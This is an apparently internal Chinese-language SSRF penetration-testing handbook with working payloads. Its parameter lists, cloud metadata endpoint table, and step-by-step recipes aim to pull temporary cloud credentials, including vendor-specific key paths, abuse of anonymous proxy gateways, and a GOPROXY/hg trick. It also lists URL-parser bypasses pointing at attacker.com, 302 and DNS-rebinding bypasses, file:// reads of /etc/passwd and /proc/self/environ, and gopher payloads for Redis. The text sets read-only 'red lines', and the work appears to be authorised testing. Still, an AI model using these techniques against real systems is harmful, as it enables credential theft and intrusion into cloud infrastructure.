> 短表「云厂商元数据路径差」「公开 GOPROXY」用标题搜。英文补充/附件已砍；云元数据路径差和绕过仍在上半。  
> 新增来自 class01 `cloud-metadata` / class02 `ssrf` + `URL_PARSER_TRICKS` / class04 `ssrf` 库整理；来源方实测标转述，未逐条复测。  
> **红线：** 只证明可达/数据/凭据；不扫 /24、不写 Redis/cron/webshell、不 Docker create/K8s exec、不 dump、不 DoS。OOB 用团队可控，公共 OOB 不带目标标识。

# SSRF 测试手册

## 0. 先找面 + 先防假洞

### 0.1 入口清单（参数名不是白名单）

| 功能 | 常见参数/路径 |
|---|---|
| 图片/头像/封面/截图 | `imageUrl` `avatar` `cover` `imgUrl` `picUrl` `fileUrl` `photo` |
| URL 预览 / 抓取 | `url` `link` `targetUrl` `sourceUrl` `remoteUrl` `fetch` `preview` `load` `open` |
| Webhook / 回调 | `webhook` `notify_url` `callback` `redirect_url` `returnUrl` `jumpUrl` |
| 导入 / 转换 | `import` `convert` `pdf` `html2pdf` `screenshot` `render` `file` `doc` |
| RSS / 订阅 | `feed` `rss` `atom` `subscribe` `source` |
| SSO / SAML | `metadata` `idp` `issuer` `saml` `xmlUrl` |
| AI / Agent | `fileUrls` `url` `model` gateway `proxy?targetUrl`；工具 URL 拉取 |
| 包代理 / 制品 | GOPROXY `/go/`、npm/pip proxy、远程仓库 URL |

> 从 JS/抓包/回包找参数，不靠字典；**前端有 URL 输入 ≠ 服务端会拉取**，先过 §0.2。

### 0.2 伪 SSRF 决定性验证（防虚假漏洞）

同一接口，URL 参数分别指向 4 类地址，各发 1 次，比时间/状态/内容：

| 目标 | 预期 |
|---|---|
| `http://127.0.0.1:1/a` | 本机快速拒绝（基线） |
| `http://<内网存活IP>:<port>/` | 服务端真拉取 → 内网响应/错误差异 |
| `http://10.255.255.1:80/a` | 黑洞：真拉取 → 固定 5s 超时 |
| `http://169.254.169.254/...` 或 `http://100.100.100.200/...` | 真拉取 → 元数据/明显差异 |

判定：
- 四类都同样快速/同样 ok → **服务端没拉取** → 伪 SSRF。
- 黑洞明显超时，且内网/元数据有差异 → 确实在拉取。
- 读接口、写接口（add/update）分别验证；“保存 URL 字段”和“发起请求”是两回事。
- 异步消费（保存时不发、管理侧/定时任务再取）时序探针测不到 → 用 OOB 或管理侧复现。

**三态判据：** 可达 = 0.3-1.2s 业务响应；内容被真实处理 = 再取一次真实对象拿回字节；不可达 = 固定 5s 超时（报错可能回显内网 IP:port/内部服务名）。只看状态码会把“不可达”误判为“被拦”。

### 0.3 OOB / 盲打

- 用**团队可控** OOB（自建 interactsh / Burp Collaborator / 自建 DNS）；公共 OOB 不带目标标识。
- 打 `http://<oob>/` 看 DNS/HTTP 是否回来；只回 DNS = 出网可达，不等于打到内网。
- 时间盲：黑洞地址 vs 基线；5s 稳定差 = 同步拉取。
- 错误盲：`forbidden` / `network unreachable` / `no such host` / 公网解析成功但 unreachable —— 可做内网存在性 oracle（见下）。
- 异步：webhook/回调/导入任务/管理侧取图；用 OOB 等回调，别只看保存回包。

**内网 DNS 五态（按回显，来源方实战）：**
`forbidden` = 私网过滤命中（反证内网主机/域名存在）；`network unreachable` = 未过滤但无路由；`no such host` = NXDOMAIN，常泄露内网 DNS 解析器地址；公网域解析成功但 unreachable = 无公网出口路由（回连带外只有 DNS 通道）。

### 0.4 假点

- 只回 DNS/HTTP 到自己的 OOB，没打到内网 → 只证出网，不证内网。
- URL 解析报错/403/WAF 拦截页 → 不等于服务端拉取。
- 302 没被跟随；只保存 URL 没发请求；异步未复现。
- 只拉到公开页面/自己的站；只拿到 403/默认页。
- 只测一个参数名/只测 POST body；查询串/路径段/表单/header 也是通道。

## 1. 内网探测（小样本，不扫 /24）

确认能拉取后，只选 **3-5 个**高价值目标，一次一个假设：

| 目标 | 只读证明 |
|---|---|
| `127.0.0.1:6379` Redis | `PING` / `INFO`；**不写** |
| `127.0.0.1:9200` Elasticsearch | `_cat/indices` / `_search?size=1` |
| `127.0.0.1:2375` Docker API | `version` / `containers/json`；**不 create** |
| `127.0.0.1:10255` Kubelet | `/pods`（只读）；10250 常要认证 |
| `127.0.0.1:2379` etcd | `/v2/keys/?recursive=true`（只读） |
| `127.0.0.1:3306` MySQL | TCP 连接/时间差；不爆破 |
| `127.0.0.1:8088` YARN / `:8080` 内网 Web | 首页/版本；不提交 job |

> 10.x / 172.16-31.x / 192.168.x 只做少量候选，不跑 for 1..254；不触发内网扫描/DoS。中间件细节见 `info-leak-test.md` §五。

## 2. 云元数据（重点）

| 云 | 地址 | 头 / 条件 | 取什么 |
|---|---|---|---|
| AWS EC2 IMDSv1 | `http://169.254.169.254/latest/meta-data/` | 无 | `iam/security-credentials/`、`user-data` |
| AWS IMDSv2 | 先 `PUT /latest/api/token` | `X-aws-ec2-metadata-token-ttl-seconds: 21600`；GET 带 `X-aws-ec2-metadata-token` | 能自定义方法/头时打；多数 SSRF 不支持 PUT |
| AWS ECS | `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | 从环境变量取 URI | 任务角色临时凭据 |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` | `instance/service-accounts/default/token` |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` | `identity/oauth2/token` |
| 阿里云 | `http://100.100.100.200/latest/meta-data/` | 无 | `ram/security-credentials/`（**不是 169.254**） |
| 腾讯云 | `http://metadata.tencentyun.com/latest/meta-data/` | 无 | `cam/security-credentials/` |
| 华为云 | `http://169.254.169.254/openstack/latest/meta_data.json` | 无 | OpenStack 元数据 |
| 火山引擎 | `http://100.96.0.96/latest/` | 无 | 元数据/凭据 |
| DigitalOcean | `http://169.254.169.254/metadata/v1.json` | 无 | `user-data`/网络 |
| Oracle Cloud | `http://169.254.169.254/opc/v2/instance/` | `Authorization: Bearer Oracle` | instance metadata/ssh keys |
| OpenStack | `http://169.254.169.254/openstack/latest/meta_data.json` | 无 | 元数据 |
| Kubernetes | `file:///var/run/secrets/kubernetes.io/serviceaccount/token`；`http://kubernetes.default.svc/api/v1/namespaces/default/pods` | 带 SA token | Pods/Secrets；kubelet `10255/pods`、etcd `2379/v2/keys` |
| IPv6 | AWS `http://[fd00:ec2::254]/latest/meta-data/`；GCP `http://[fd20:ce::254]/...` | 按厂商文档核对 | IPv4 被拦时试 |

> **凭据验证：** 读到 `TmpSecretId/TmpSecretKey/Token`（或 AccessKeyId/Secret）后，按认钥闸做 **一次** `GetCallerIdentity` 只读证明，然后停；不 list/download/write/横向。只读到 instance-id/目录 → 还没成。  
> **红线：** 元数据凭据 = P0；截图/记实值即止；不拿凭据连内网、不批量导出、不调写接口。

### 2.1 路径差 / 回环拦了元数据没拦 / 云开发匿名代理（短表有指针）

认：云厂商元数据；或云开发 / HTTP 网关 path 带 `proxy`，参数是 `targetUrl` / `url` / `callback`；有匿名登录（`signin/anonymously` 一类）就能拿到 token。

打：

1. **过滤对照。** 先打 `http://127.0.0.1/`，再打 `http://厂商元数据域名/latest/meta-data/` 和 `http://169.254.169.254/latest/meta-data/`。回环 403、`Forbidden Loopback` ≠ 元数据也拦了。只拦回环字符串、不按解析后的 IP 再拦云元数据域名，继续打。
2. **钥匙路径。** 目录通了先读角色名（阿里 `ram/security-credentials/`；腾讯 `cam/security-credentials/` 下列表）。再取临时钥匙：`cam/security-credentials/角色名` 常 404，**再打** `cam/service-role-security-credentials/角色名`（腾讯 CAM 变体）。按 AWS `iam/security-credentials/` 菜谱在 404 停手 = 漏钥匙。
3. **匿名网关当入口。** 官方演示环境、匿名登录拿到的 token，**不当「已经登录、权限内」**。带着它打 `*proxy*` 的 URL 参。别的环境同一接口可能禁掉，换环境继续试，不把一处禁掉当成全产品安全。
4. **固定 POST 的开放代理。** 直打元数据 405（IMDS 只吃 GET）≠ 没洞。先打公网 302（`redirect-to` 一类）把 Location 指到 `http://100.100.100.200/latest/meta-data/ram/security-credentials/角色`，让代理跟跳转时改成 GET。钥拿去 STS GetCallerIdentity。

算成：回显元数据正文，或拿到临时凭据并经一次 `GetCallerIdentity` 对上主账号。ListBuckets 403 别停，再签 CLS `DescribeConfigs` 看采集配置/主题。只读到 instance-id、钥匙 404 或调不通 → 还没成。

假点：代理只允许模型厂商白名单、元数据也 403；匿名开了但代理对匿名关死；钥匙是窄角色且没证明能调任何云 API（半条，别空喊接管全账号）。单站没中不删短表这行。

### 2.2 公开 GOPROXY（短表有指针）

认：公开 GOPROXY（`/go/`、模块 `/@v/list`）会按模块路径做 `?go-get=1` 再跟 VCS。**不是**上一节云开发 `*proxy*`。

打（不登录）：

1. 模块路径写成自己的域。  
2. 页上 `go-import` 用 **hg** + `http://厂商元数据域名/...`（git HTTPS 常超时）。  
3. RFC1918 Forbidden ≠ 元数据域名也拦。目录通了钥匙走 `cam/service-role-security-credentials/角色`（同上一节第 2 步）。

算成：hg 报错/回显出元数据或临时钥匙，再 GetCallerIdentity 问出 AccountId。

假点：不是 GOPROXY / 模块路径不会 `go-get`；元数据域名也被拦（不只 Forbidden RFC1918）；hg 也不跟且出不了钥；钥调不通。单站没中不删短表这行。

## 3. 绕过

### 3.1 IP 变体

```
127.0.0.1 → 2130706433 / 0177.0.0.1 / 0x7f000001 / 0x7f.0x0.0x0.0x1
          → 127.1 / 0 / 0.0.0.0 / [::1] / [::ffff:127.0.0.1]
          → localhost / localhost. / 127.0.0.1.nip.io / 127.0.0.1.sslip.io
169.254.169.254 → 0xa9fea9fe / 2852039166 / [::ffff:169.254.169.254] / 169.254.169.254.nip.io
NAT64: [64:ff9b:1::7f00:1]（NAT64 local-use /48；well-known 64:ff9b::/96 常被拦，按目标解析链核对）
```

### 3.2 URL 解析差（校验器 vs 请求库）

| 形态 | 校验器可能看到 | 请求库可能打到 |
|---|---|---|
| `http://127.0.0.1@attacker.com` | 含 127.0.0.1 | attacker.com（userinfo） |
| `http://attacker.com#@127.0.0.1` | 含 127.0.0.1 | attacker.com（fragment） |
| `http://attacker.com\@127.0.0.1` | 含 127.0.0.1 | 按库不同，可能 attacker.com |
| `http:////127.0.0.1` | 相对/畸形 | 127.0.0.1 |
| `http://[::ffff:127.0.0.1]` | IPv6 字符串 | 127.0.0.1 |
| `http://127.0.0.1:80@attacker.com` | 含 127.0.0.1:80 | attacker.com |
| `http://127.0.0.1%00.attacker.com` | 127.0.0.1 | 可能截断到 127.0.0.1 |
| `http://127.0.0.1%2f@attacker.com` | 127.0.0.1 | 按解码顺序 |
| `http://attacker.com?.127.0.0.1` / `#127.0.0.1` | 含 127.0.0.1 | attacker.com |

> 解析差按目标请求库验证；不要假设所有库一样。更多变体见 `api-gateway-test.md` 路径/方法绕过。

### 3.3 重定向 / DNS rebinding

- **302 绕过**：`url=https://attacker.com/r` → 302 `Location: http://169.254.169.254/...`；应用只校验初始域、跟随跳转。
- **多跳/同域跳**：`r1 → r2 → 内网`，绕过只查第一跳的过滤器。
- **DNS rebinding**：第一次解析公网 IP 过校验，第二次解析内网；用自建 DNS TTL=0 或受控 rebinder。只做 1-2 次，不刷。
- **Host/URL 混淆**：`http://target.com@internal`、`http://internal#target.com`；按解析器验证。

### 3.4 协议

| 协议 | 用途 | 注意 |
|---|---|---|
| `file://` | 读 `/etc/passwd`、`/proc/self/environ`、`/proc/net/tcp` | 只读证明；不读他人业务文件 |
| `gopher://` | 构造 TCP 到 Redis/MySQL/FastCGI/SMTP | 只读 `PING/INFO`；不写/不 cron |
| `dict://` | Redis `INFO`、服务 banner | 只读 |
| `ldap://` / `ftp://` / `sftp://` / `tftp://` | 触发外连/凭据探测 | 只做可达性，不爆破 |
| `jar://` / `netdoc://` | Java 解析器特性 | 按目标栈，别硬套 |

### 3.5 gopher 只读（不写）

```
Redis PING：
gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0APING%0D%0A
Redis INFO：
gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0AINFO%0D%0A
```
> **禁止** `FLUSHALL` / `CONFIG SET dir/dbfilename` / `SAVE` / 写 cron/SSH key/webshell；只读 `PING/INFO` 证明 Redis 可达即可。MySQL/FastCGI/SMTP 同理，只做 banner/只读，不写数据。

### 3.6 COS 回源竞态（见了回源再打）

认：业务从 COS/OSS **取对象**，桶上配了「对象不存在则回源」到你能控的源；你还能对**同一 key** PUT 和 DELETE。没回源配置不要空打。

打：

1. 回源指到你的站，源上 302 到元数据或内网。  
2. 对同一 key 一边 PUT（检测时对象在，不回源）、一边 DELETE（真正 GET 时对象没了 → 回源跟 302）。并发见 `race-condition-test.md`。  
3. 看业务下载/导入是否打到你的源或内网。

算成：业务侧跟到内网/元数据（回显、带外或导入结果里有）。只证明回源能配、没打到内网 → 没成。

假点：回源不跟 302；检测和下载走同一时刻缓存；你控不了回源目标。不进短表（要自己能配回源，偏窄）。

## 4. 证据 / 假点 / 红线

| 算成 | 不算 |
|---|---|
| OOB 收到目标服务器请求，且内网/元数据有差分 | 只收到自己 OOB 的 DNS/HTTP |
| 读到内网服务只读数据/元数据正文 | 只 403/默认页/解析错误 |
| 元数据临时凭据经一次 GetCallerIdentity 对上账号 | 只读到 instance-id/目录；钥调不通 |
| 能访问内网管理面并读到数据（只读样本） | 只证明端口开/只连上 |

**红线：** 不扫 /24、不爆破、不 DoS、不写 Redis/cron/webshell、不 Docker create/K8s exec、不 dump、不批量导出、不拿元数据凭据横向。只打一枪差分，证明即停。  
**报告：** 落不落只认 `vuln-report-format`；只出外带没打到内网 → 低价值，别当高危；元数据凭据按 format 定级，认钥闸一次只读证明。

## 5. 相关模块

- 中间件/端口：`info-leak-test.md` §五
- 上传/对象存储：`file-upload-test.md`
- 竞态：`race-condition-test.md`
- Agent/工具 URL 拉取：`agent-tool-exec-test.md`
- 网关/路径解析：`api-gateway-test.md` / `401-403-bypass.md`
- WAF：`waf-bypass.md`；SSRF 进站节奏：`dig-scope` §4.2.1
- 短表：`打穿短表.md`
